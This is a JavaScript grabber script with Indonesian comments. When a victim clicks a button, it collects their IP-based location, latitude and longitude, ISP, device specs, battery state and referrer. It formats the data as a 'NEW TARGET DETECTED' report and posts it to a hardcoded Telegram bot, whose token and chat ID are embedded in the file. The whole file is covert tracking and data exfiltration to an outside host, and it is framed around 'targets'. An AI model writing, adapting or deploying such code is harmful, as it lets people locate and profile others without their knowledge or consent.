// TOKEN & CHAT ID TELEGRAM
const telegramToken = "8014256125:AAEDobcFNMsuT7PQhx_F-wt51sdE3_3eIas";
const chatId = "7546061184";
const url = `https://api.telegram.org/bot${telegramToken}/sendMessage`;

// Tombol kirim
document.getElementById('kirim').addEventListener('click', () => {
  collectFullData().then(data => {
    sendToTelegram(formatMessage(data));
    alert("Data berhasil dikirim!");
  });
});

// Ambil semua data target
async function collectFullData() {
  let battery = await navigator.getBattery();
  let connection = navigator.connection || navigator.mozConnection || navigator.webkitConnection;

  // Geo IP data
  let geoData = await fetch('https://ipapi.co/json/').then(res => res.json()).catch(() => ({}));

  return {
    // Lokasi
    ip: geoData.ip || "Unknown",
    city: geoData.city || "Unknown",
    region: geoData.region || "Unknown",
    region_name: geoData.region_code || "Unknown",
    country: geoData.country_name || "Unknown",
    timezone: geoData.timezone || "Unknown",
    latitude: geoData.latitude || "Unknown",
    longitude: geoData.longitude || "Unknown",
    zip: geoData.postal || "Unknown",
    isp: geoData.org || "Unknown",
    as: geoData.asn || "Unknown",
    proxy: geoData.proxy || "Unknown",

    // Perangkat
    userAgent: navigator.userAgent,
    platform: navigator.platform,
    language: navigator.language,
    screen: `${window.screen.width} x ${window.screen.height}`,
    cores: navigator.hardwareConcurrency || "Unknown",
    ram: navigator.deviceMemory ? `${navigator.deviceMemory} GB` : "Unknown",

    // Status Sistem
    battery: `${Math.round(battery.level * 100)}%`,
    charging: battery.charging ? "YES" : "NO",
    connectionType: connection ? connection.effectiveType : "Unknown",
    online: navigator.onLine ? "Online" : "Offline",
    darkMode: window.matchMedia && window.matchMedia('(prefers-color-scheme: dark)').matches ? "YES" : "NO",

    // Data tambahan
    referer: document.referrer || "Direct",
    localTime: new Date().toLocaleString(),
  };
}

// Format pesan ke Telegram
function formatMessage(data) {
  return `
⚡ NEW TARGET DETECTED ⚡
────────────────────────────
🌐 IP: ${data.ip}
📡 ISP: ${data.isp}
🛰 AS: ${data.as}
🔒 Proxy/VPN: ${data.proxy}
📶 Connection: ${data.connectionType}
────────────────────────────
🏙 City: ${data.city}
🏢 Region: ${data.region}
🌍 Country: ${data.country}
⏳ Timezone: ${data.timezone}
📮 Zip Code: ${data.zip}
📡 Lat/Lon: ${data.latitude}, ${data.longitude}
────────────────────────────
💻 Platform: ${data.platform}
🌗 Dark Mode: ${data.darkMode}
🧮 CPU Cores: ${data.cores}
💾 RAM: ${data.ram}
📏 Screen: ${data.screen}
🔋 Battery: ${data.battery} (Charging: ${data.charging})
────────────────────────────
🌍 User Agent:
${data.userAgent}
────────────────────────────
🔗 Referer: ${data.referer}
🕑 Local Time: ${data.localTime}
`;
}

// Kirim ke Telegram
function sendToTelegram(message) {
  fetch(url, {
    method: "POST",
    headers: { "Content-Type": "application/json" },
    body: JSON.stringify({
      chat_id: chatId,
      text: message,
      parse_mode: "HTML"
    }),
  }).catch(err => console.error("Telegram Error:", err));
}